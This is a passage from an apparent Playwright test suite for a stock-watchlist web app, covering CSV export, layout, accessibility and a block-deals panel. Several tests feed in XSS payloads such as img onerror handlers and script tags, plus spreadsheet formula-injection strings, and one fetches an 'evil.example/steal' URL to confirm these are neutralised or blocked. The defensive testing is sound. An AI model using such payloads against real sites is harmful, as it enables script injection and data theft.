    assert page.locator("#rail-list li.row").count() == 10, "the last data stays on screen"
    be.offline = False
    page.evaluate("document.dispatchEvent(new Event('visibilitychange'))")
    page.wait_for_selector("#banner", state="hidden")


# ----- export -------------------------------------------------------------------------------------------------------------------

def test_the_export_is_a_csv_of_the_members_own_list_and_defuses_formulas(open_page):
    def spicy(be):
        be.items[0]["notes"] = '=HYPERLINK("http://evil.example","x")'
        be.items[1]["group_name"] = "+Danger"
        be.items[2]["notes"] = "@SUM(1,1), plain"
    page, _ = open_page(setup=spicy)
    with page.expect_download() as dl:
        page.click("text=Export my list (CSV)")
    assert re.fullmatch(r"nuvont-watchlist-2026-12-01\.csv", dl.value.suggested_filename)
    data = Path(dl.value.path()).read_bytes().decode("utf-8")
    assert data.startswith("﻿")
    rows = list(csv.reader(io.StringIO(data.lstrip("﻿"))))
    assert rows[0] == ["Ticker", "Company", "Exchange", "Group", "LTP (INR)", "Change %", "Market cap (INR Cr)", "P/E", "ROCE %", "Price as of", "Note"]
    by = {r[0]: r for r in rows[1:]}
    assert len(by) == 10 and "DEMOMETAL" not in by, "only the member's own list, not the shared one"
    assert by["DEMOFORGE"][10] == '\'=HYPERLINK("http://evil.example","x")', "a spreadsheet will show this as text"
    assert by["DEMOPHARMA"][3] == "'+Danger" and by["DEMOBANK"][10] == "'@SUM(1,1), plain"
    assert by["DEMOBANK"][5] == "-1.01" and by["DEMOBANK"][6] == "14390.2", "real numbers stay numbers, market cap in crores"
    assert by["DEMOFAB"][4] == "" and by["DEMOFAB"][2] == "BSE"
    assert by["DEMOFORGE"][1] == "Demo Forge Industries Ltd" and by["DEMOFORGE"][9].startswith("2026-12-01T05:49")
    assert "lakh" not in data.lower()


# ----- hostile data -------------------------------------------------------------------------------------------------------------

def test_names_and_text_from_the_database_are_shown_as_text_and_never_run(open_page):
    page, be = open_page()
    search_and_pick(page, "XSSTEST", "XSSTEST")
    page.wait_for_selector("#rail-list li.row:has-text('XSSTEST')")
    card = page.locator("#work .card", has_text="XSSTEST")
    assert '<img src=x onerror="window.__pwned=1"> Ltd' in card.inner_text()
    assert '<b onmouseover="window.__pwned=1">Sector</b>' in card.inner_text()
    row(page, "XSSTEST").locator(".row-main").click()
    page.wait_for_selector(".note-ta")
    assert '<img src=x onerror="window.__pwned=1"> Ltd' in page.inner_text("#work h1")
    assert page.locator("#work img, #rail img, #work b[onmouseover], .res img").count() == 0
    assert page.evaluate("window.__pwned") is None
    assert page.problems == []


def test_the_policy_itself_blocks_other_hosts_injected_scripts_and_remote_images(open_page):
    page, be = open_page()
    assert page.evaluate("fetch('https://evil.example/steal?x=1').then(() => 'sent', () => 'blocked')") == "blocked"
    assert page.evaluate("fetch('https://abcdefghijkl.supabase.co.evil.example/x').then(() => 'sent', () => 'blocked')") == "blocked"
    page.evaluate("(() => { const s = document.createElement('script'); s.textContent = 'window.__x = 1'; document.head.appendChild(s); })()")
    assert page.evaluate("window.__x") is None
    assert page.evaluate("new Promise(r => { const i = new Image(); i.onload = () => r('loaded'); i.onerror = () => r('blocked'); i.src = 'https://evil.example/p.png'; })") == "blocked"
    assert be.foreign == [], "nothing reached the network"


def test_the_whole_visit_touches_only_this_site_and_the_project(open_page):
    page, be = open_page()
    row(page, "DEMOFORGE").locator(".row-main").click()
    page.wait_for_selector(".note-ta")
    page.click(".switch button:has-text('Desk Core')")
    page.click(".switch button:has-text('My Watchlist')")
    assert be.foreign == []
    assert all(r["apikey"] == wb.PUBLISHABLE for r in be.log)
    assert page.problems == []


# ----- layout ---------------------------------------------------------------------------------------------------------------------

def test_desktop_is_a_split_pane_with_a_sticky_rail_and_nothing_overflows(open_page):
    page, _ = open_page(viewport=(1440, 900))
    box = page.locator("#rail").bounding_box()
    assert 340 <= box["width"] <= 360 and box["x"] == 0
    assert page.eval_on_selector("#rail", "e => getComputedStyle(e).position") == "sticky"
    assert page.is_visible("#work") and page.is_hidden("#msw") and page.is_hidden(".back") if page.locator(".back").count() else True
    assert page.evaluate("document.documentElement.scrollWidth <= window.innerWidth")
    cols = page.eval_on_selector("#work .cards", "e => getComputedStyle(e).gridTemplateColumns.split(' ').length")
    assert cols == 3, "three cards across at 1440"
    row(page, "DEMOFORGE").locator(".row-main").click()
    page.wait_for_selector(".note-ta")
    assert page.evaluate("document.documentElement.scrollWidth <= window.innerWidth")
    assert page.eval_on_selector("#rail", "e => e.getBoundingClientRect().top") == 60, "the rail stays put while the company scrolls"


def test_mobile_has_a_watchlist_and_a_digest_switcher_and_a_full_company_view_with_a_back_bar(open_page):
    page, _ = open_page(viewport=(390, 844))
    fits = "document.documentElement.scrollWidth <= window.innerWidth"
    assert page.is_visible("#msw") and page.is_visible("#rail") and page.is_hidden("#work") and page.evaluate(fits)
    page.click("#m-digest")
    assert page.is_visible("#work") and page.is_hidden("#rail") and page.locator("#work .card").count() == 10 and page.evaluate(fits)
    assert page.eval_on_selector("#work .cards", "e => getComputedStyle(e).gridTemplateColumns.split(' ').length") == 1
    page.click("#m-rail")
    page.locator("#rail-list li.row", has_text="DEMOFORGE").locator(".row-main").click()
    page.wait_for_selector(".note-ta")
    assert page.is_visible(".back") and page.is_hidden("#rail") and page.is_hidden("#msw") and page.evaluate(fits)
    assert "Demo Forge Industries Ltd" in page.inner_text("#work h1")
    page.click(".back")
    assert page.is_visible("#rail") and page.is_visible("#msw")
    assert page.problems == []


def test_on_a_phone_the_row_actions_sit_behind_a_menu_button_not_a_hover(open_page):
    page, be = open_page(viewport=(390, 844))
    r = row(page, "DEMOTEXT")
    r.hover()
    assert r.locator(".acts").is_hidden()
    r.locator(".dots").click()
    assert r.locator(".acts").is_visible()
    r.locator(".acts button", has_text="Remove").click()
    r.locator(".acts button.danger").click()
    wait_until(page, "document.querySelectorAll('#rail-list li.row').length === 9")
    assert reqs(be, "DELETE", "/watchlist_items")


def test_the_page_can_be_used_from_the_keyboard_and_labels_its_controls(open_page):
    page, _ = open_page()
    unlabeled = page.eval_on_selector_all("input, select, textarea, button", """els => els.filter(e => !e.closest('[hidden]') &&
        !(e.getAttribute('aria-label') || (e.labels && e.labels.length) || e.textContent.trim() || e.title)).map(e => e.outerHTML.slice(0, 80))""")
    assert unlabeled == []
    page.focus("#find")
    focused = page.evaluate("document.activeElement.id")
    assert focused == "find"
    assert page.eval_on_selector("#rail-list .row-main", "e => e.getAttribute('aria-label')").startswith("Demo")


# ----- block deals -----------------------------------------------------------------------------------------------------------

def deals_of(be, ticker, since="2026-11-01"):
    return [r for r in be.blocks if r["ticker"] == ticker and r["deal_on"] >= since]


def blk_rows(page):
    """Each deal as [side, client, date, shares and price line, value]."""
    return [[c.strip() for c in r] for r in page.eval_on_selector_all(".blk-list li.blk", "rs => rs.map(r => [...r.children].map(c => c.textContent))")]


def test_the_block_deals_panel_lists_recent_deals_and_totals_each_side_in_crores(open_page):
    page, be = open_page()
    open_company(page, "DEMOFORGE")
    t = panel_text(page, "Block deals")
    assert t.startswith("Block deals NSE · information only Last 30 days All stored")
    inside = deals_of(be, "DEMOFORGE")
    for side, label in (("BUY", "Buy side"), ("SELL", "Sell side")):
        rows = [r for r in inside if r["side"] == side]
        value, qty = sum(r["value_cr"] or 0 for r in rows), sum(r["quantity"] for r in rows)
        assert f"{label} ₹ {value:.2f} Cr {len(rows)} deals · {indian(qty)} shares" in t, label
    assert "Buy side ₹ 218.59 Cr 6 deals" in t and "Sell side ₹ 181.66 Cr 5 deals" in t and "1 without a price" in t
    rows = blk_rows(page)
    assert len(rows) == 8, "the eight newest are shown first"
    assert rows[0] == ["Sell", "Demo Capital Partners LLP", "30 Nov 2026", f"{indian(1250000)} shares at ₹ 1,265.50", "₹ 158.19 Cr"]
    assert rows[1] == ["Buy", "Demo Growth Fund A", "30 Nov 2026", f"{indian(1250000)} shares at ₹ 1,265.50", "₹ 158.19 Cr"]
    assert rows[2] == ["Buy", "Demo Insurance Co Ltd", "27 Nov 2026", f"{indian(400000)} shares at ₹ 1,240.00", "₹ 49.60 Cr"]
    assert rows[4] == ["Buy", "Demo Overseas Fund (price not given)", "12 Nov 2026", f"{indian(20000)} shares · price not given", "—"], "no price: a dash, never zero"
    page.click("text=Show all 11")
    assert len(blk_rows(page)) == 11 and page.locator("button", has_text="Show fewer").count() == 1
    page.click("text=Show fewer")
    assert len(blk_rows(page)) == 8
    page.click(".chip:has-text('All stored')")
    t = panel_text(page, "Block deals")
    assert "Buy side ₹ 273.59 Cr 7 deals" in t and "Sell side ₹ 181.66 Cr 5 deals" in t, "the August deal joins the totals"
    page.click("text=Show all 12")
    assert blk_rows(page)[-1][1] == "Demo Old Fund" and len(blk_rows(page)) == 12
    assert page.locator('.chip:has-text("All stored")').get_attribute("aria-pressed") == "true"
    assert "totalled separately because a trade may be listed for both its buyer and its seller" in t and "Value is shares × price in ₹ crore" in t
    for word in ("recommend", "target", "should", "opportunity", "upside", "lakh"):
        assert word not in t.lower(), word
    assert page.problems == []


def test_every_amount_in_the_block_deals_panel_is_in_crores_or_rupees_per_share_and_a_percentage_is_never_made_up(open_page):
    page, _ = open_page()
    open_company(page, "DEMOFORGE")
    t = panel_text(page, "Block deals")
    assert not re.search(r"\b(lakh|lac|thousand|million)s?\b|₹\s*[\d,.]+\s*(L|K|M)\b", t, re.I)
    assert "%" not in t
    for cell in page.eval_on_selector_all(".blk-list .b-v", "cs => cs.map(c => c.textContent)"):
        assert cell == "—" or re.fullmatch(r"₹ \d{1,3}(,\d{2})*(,\d{3})?\.\d{2,4} Cr", cell), cell
    for line in page.eval_on_selector_all(".blk-list .b-q", "cs => cs.map(c => c.textContent)"):
        assert re.fullmatch(r"[\d,]+ shares( at ₹ [\d,]+\.\d{2}| · price not given)", line), line


def test_a_company_with_no_deals_says_so_one_with_old_deals_only_says_where_they_are_and_a_missing_table_is_explained(open_page):
    page, be = open_page()
    open_company(page, "DEMOCHEM")
    t = panel_text(page, "Block deals")
    assert "No block deals stored for this stock yet" in t and "the last 180 days are kept" in t and page.locator(".blk-list").count() == 0
    open_company(page, "DEMOPHARMA")
    t = panel_text(page, "Block deals")
    assert "Sell side ₹ 26.40 Cr 1 deal · 3,00,000 shares" in t and "Buy side — No deals" in t, "only the November sale is inside thirty days"
    page.click(".chip:has-text('All stored')")
    t = panel_text(page, "Block deals")
    assert "Buy side ₹ 12.90 Cr 1 deal · 1,50,000 shares" in t
    page2, _ = open_page(setup=lambda be: be.blocks.__init__([r for r in be.blocks if r["ticker"] == "DEMOPHARMA" and r["deal_on"] < "2026-11-01"]))
    open_company(page2, "DEMOPHARMA")
    assert "No block deals in the last 30 days. Choose All stored to see older ones." in panel_text(page2, "Block deals")
    page3, _ = open_page(setup=lambda be: be.fail.__setitem__("block_deals", 404))
    open_company(page3, "DEMOFORGE")
    t = panel_text(page3, "Block deals")
    assert "Block deals are not available right now" in t and page3.locator(".blk-list").count() == 0
    assert "Results" in page3.inner_text("#work") and toast(page3) == "" and page3.locator(".panel h2", has_text="Trading activity").count() == 1, "nothing else is lost"
    assert page.problems == [] and page2.problems == [] and page3.problems == []


def test_the_overview_marks_stocks_with_a_deal_in_the_last_week_and_the_chip_shows_only_those(open_page):
    page, be = open_page()
    assert page.locator(".chip", has_text="Block deals").inner_text().replace("\n", "") == "Block deals2"
    cues = page.eval_on_selector_all("#work .card", "cs => cs.map(c => [c.querySelector('.c-s').textContent, (c.querySelector('.c-blk') || {}).textContent || ''])")
    got = {c[0].split(" · ")[0]: c[1] for c in cues if c[1]}
    assert got == {"DEMOFORGE": "Block deals in the last 7 days · latest 30 Nov", "DEMOPHARMA": "Block deals in the last 7 days · latest 26 Nov"}
    assert "Block deals in the last 7 days" in page.locator("#work .card", has_text="DEMOFORGE").first.get_attribute("aria-label")
    page.click(".chip:has-text('Block deals')")
    shown = page.eval_on_selector_all("#work .card .c-s", "ss => ss.map(s => s.textContent.split(' · ')[0])")
    assert sorted(shown) == ["DEMOFORGE", "DEMOPHARMA"] and page.locator(".chip:has-text('Block deals')").get_attribute("aria-pressed") == "true"
    page.click(".chip:has-text('All')")
    assert page.locator("#work .card").count() == 10
    assert page.problems == []


def test_with_no_recent_deals_the_chip_is_there_and_says_so_and_with_no_table_it_is_not_there_at_all(open_page):
    page, _ = open_page(setup=lambda be: be.blocks.clear())
    assert page.locator(".chip", has_text="Block deals").inner_text().replace("\n", "") == "Block deals0" and page.locator("#work .c-blk").count() == 0
    page.click(".chip:has-text('Block deals')")
    assert "None of these stocks has a block deal in the last 7 days" in page.inner_text("#work")
    page2, _ = open_page(setup=lambda be: be.fail.__setitem__("block_deals", 404))
    chips = page2.eval_on_selector_all(".chip", "els => els.map(e => e.textContent)")
    assert chips == ["All10", "With updates today2", "Filings2", "News2"] and page2.locator("#work .card").count() == 10 and page2.locator("#work .c-blk").count() == 0
    assert toast(page2) == "" and page.problems == [] and page2.problems == []


def test_a_deal_that_arrives_later_shows_up_on_the_next_refresh_after_a_quarter_of_an_hour_and_not_before(open_page):
    page, be = open_page()
    be.blocks.append(wb._deal(40, "DEMOTEXT", "2026-11-30", "BUY", 90_000, 410.0, "Demo Late Fund"))
    n = len([r for r in be.log if r["path"].endswith("/block_deals")])
    page.evaluate("document.dispatchEvent(new Event('visibilitychange'))")
    page.wait_for_timeout(300)
    assert len([r for r in be.log if r["path"].endswith("/block_deals")]) == n, "a quiet poll does not ask again within fifteen minutes"
    assert page.locator(".chip", has_text="Block deals").inner_text().replace("\n", "") == "Block deals2"
    page.clock.set_fixed_time(wb.NOW + __import__("datetime").timedelta(minutes=20))
    page.evaluate("document.dispatchEvent(new Event('visibilitychange'))")
    wait_until(page, "[...document.querySelectorAll('.chip')].some(c => c.textContent === 'Block deals3')")
    assert "latest 30 Nov" in page.locator("#work .card", has_text="DEMOTEXT").inner_text()
    assert page.problems == []


def test_the_page_reads_block_deals_by_ticker_with_named_columns_from_its_own_host_and_never_writes_them(open_page):
    page, be = open_page()
    open_company(page, "DEMOFORGE")
    got = [r for r in be.log if r["path"].endswith("/block_deals")]
    assert [r["method"] for r in got] == ["GET", "GET"]
    cue, detail = got
    assert cue["query"]["select"] == "ticker,deal_on,side,quantity,value_cr" and cue["query"]["deal_on"] == "gte.2026-11-24" and cue["query"]["ticker"].startswith("in.(")
    assert detail["query"]["select"] == "id,deal_on,client,side,quantity,price,value_cr" and detail["query"]["ticker"] == "eq.DEMOFORGE"
    assert detail["query"]["order"] == "deal_on.desc,id.desc" and detail["query"]["limit"] == "300"
    for r in got:
        assert "*" not in r["query"]["select"] and r["auth"].startswith("Bearer ") and r["apikey"] == wb.PUBLISHABLE
    assert not [r for r in be.log if r["path"].endswith("/block_deals") and r["method"] != "GET"] and be.foreign == []
    assert page.problems == []


def test_hostile_block_deal_values_become_plain_text_dashes_or_nothing_and_are_never_run(open_page):
    hostile = '<img src=x onerror="window.__pwned=1">'

    def poison(be):
        be.blocks += [
            wb._deal(30, "DEMOFORGE", "2026-11-29", "BUY", 1000, 1200.0, hostile),
            {**wb._deal(31, "DEMOFORGE", "2026-11-29", "HOLD", 1000, 1200.0, "Demo Not A Side"), "side": "HOLD"},
            {**wb._deal(32, "DEMOFORGE", "2026-11-29", "BUY", 1000, 1200.0, "Demo Bad Quantity"), "quantity": "<b>5</b>"},
            {**wb._deal(33, "DEMOFORGE", "2026-11-29", "SELL", 1000, 1200.0, "Demo Negative Value"), "value_cr": -5},
            {**wb._deal(34, "DEMOFORGE", "2026-11-29", "SELL", 1000, 1200.0, "Demo Bad Day"), "deal_on": "not-a-date"},
            wb._deal(35, "DEMOFORGE", "2026-11-28", "BUY", 1000, 1200.0, "N" * 400),
            {**wb._deal(36, "DEMOFORGE", "2026-11-28", "SELL", 1000, 1200.0, "Demo Text Price"), "price": "9<script>", "value_cr": None},
            {**wb._deal(37, "DEMOFORGE", "2026-11-28", "SELL", 0, 1200.0, "Demo Zero Quantity"), "quantity": 0},
            wb._deal(38, "DEMOFORGE", "2026-11-28", "BUY", 1000, 1200.0, "=HYPERLINK(\"http://evil.example\",\"x\")"),
        ]
    page, be = open_page(setup=poison)
    open_company(page, "DEMOFORGE")
    page.click(".chip:has-text('All stored')")
    page.click("text=/Show all \\d+/")
    assert page.locator("#work img").count() == 0 and page.evaluate("window.__pwned") is None
    rows = blk_rows(page)
    clients = [r[1] for r in rows]
    assert hostile in clients, "shown as the literal text it is"
    for gone in ("Demo Not A Side", "Demo Bad Quantity", "Demo Bad Day", "Demo Zero Quantity"):
        assert gone not in clients, gone
    assert max(len(c) for c in clients) <= 160 and any(c.startswith("N" * 100) for c in clients), "a name is cut at 160 characters"
    neg = next(r for r in rows if r[1] == "Demo Negative Value")
    assert neg[4] == "—", "a negative value is a dash"
    assert next(r for r in rows if r[1] == "Demo Text Price")[3:] == [f"{indian(1000)} shares · price not given", "—"]
    assert next(r for r in rows if r[1].startswith("=HYPERLINK"))[4] == "₹ 0.1200 Cr", "kept as text, never a formula, never a link"
    assert page.locator(".blk-list a").count() == 0
    assert page.problems == []


def test_on_a_phone_the_block_deals_panel_and_the_overview_cue_fit_the_screen(open_page):
    page, _ = open_page(viewport=(390, 844))
    page.click('#msw button[data-m="digest"]')
    page.wait_for_selector("#work .card .c-blk")
    assert page.evaluate("document.documentElement.scrollWidth <= window.innerWidth")
    cb = page.locator("#work .card .c-blk").first.bounding_box()
    assert cb["x"] >= 0 and cb["x"] + cb["width"] <= 390
    chips = page.locator("#work .digest .chips").bounding_box()
    assert chips["x"] >= 0 and chips["x"] + chips["width"] <= 390
    page.click(".chip:has-text('Block deals')")
    assert page.locator("#work .card").count() == 2 and page.evaluate("document.documentElement.scrollWidth <= window.innerWidth")
    page.locator("#work .card", has_text="DEMOFORGE").click()
    page.wait_for_selector(".note-ta")
    wait_until(page, "document.querySelector('#work').innerText.includes('Loading') === false")
    panel = page.locator(".panel", has=page.locator("h2", has_text="Block deals")).first
    panel.scroll_into_view_if_needed()
    pb = panel.bounding_box()
    assert pb["x"] >= 0 and pb["x"] + pb["width"] <= 390 and page.evaluate("document.documentElement.scrollWidth <= window.innerWidth")
    for box in page.locator(".blk-sum > div").all():
        b = box.bounding_box()
        assert b["x"] >= pb["x"] and b["x"] + b["width"] <= pb["x"] + pb["width"] + 1
        assert box.evaluate("e => e.scrollWidth <= e.clientWidth + 1"), "a crore figure does not spill out of its tile"
    for li in page.locator(".blk-list li.blk").all():
        b = li.bounding_box()
        assert b["x"] >= pb["x"] and b["x"] + b["width"] <= pb["x"] + pb["width"] + 1
        assert li.evaluate("e => e.scrollWidth <= e.clientWidth + 1"), "no deal spills out sideways"
        v = li.locator(".b-v").bounding_box()
        assert v["x"] >= 0 and v["x"] + v["width"] <= 390, "the value in crore is on screen without scrolling"
    assert page.locator("text=Show all 11").count() == 1 and page.problems == []


def test_on_a_laptop_and_a_tablet_the_block_deals_panel_stays_inside_the_work_area(open_page):
    for size in ((1440, 900), (1024, 768)):
        page, _ = open_page(viewport=size)
        open_company(page, "DEMOFORGE")
        panel = page.locator(".panel", has=page.locator("h2", has_text="Block deals")).first
        pb, wk = panel.bounding_box(), page.locator("#work").bounding_box()
        assert pb["x"] >= wk["x"] - 1 and pb["x"] + pb["width"] <= wk["x"] + wk["width"] + 1, size
        assert page.evaluate("document.documentElement.scrollWidth <= window.innerWidth"), size
        tiles = [b.bounding_box() for b in page.locator(".blk-sum > div").all()]
        assert abs(tiles[0]["y"] - tiles[1]["y"]) < 2, "buy and sell sit side by side"
        for v in page.locator(".blk-list .b-v").all():
            vb = v.bounding_box()
            assert vb["x"] + vb["width"] <= pb["x"] + pb["width"] and vb["x"] + vb["width"] <= size[0], ("the value in crore is fully visible", size)
        assert page.problems == []


def test_the_brand_colours_and_tabular_numerals_are_used_by_the_block_deals_panel(open_page):
    page, _ = open_page()
    open_company(page, "DEMOFORGE")
    css = page.evaluate("""() => {
        const g = (s, p) => getComputedStyle(document.querySelector(s))[p];
        return {num: g('.blk-list', 'fontVariantNumeric'), sum: g('.blk-sum .v', 'color'), buy: g('.tag.side.buy', 'color'), val: g('.b-v', 'color'), page: getComputedStyle(document.body).backgroundColor};
    }""")
    assert "tabular-nums" in css["num"]
    assert css["sum"] == "rgb(6, 54, 49)", "deep green #063631"
    assert css["buy"] == "rgb(4, 79, 72)" and css["val"] == "rgb(6, 54, 49)" and css["page"] == "rgb(244, 238, 230)", "brand greens on the cream page"
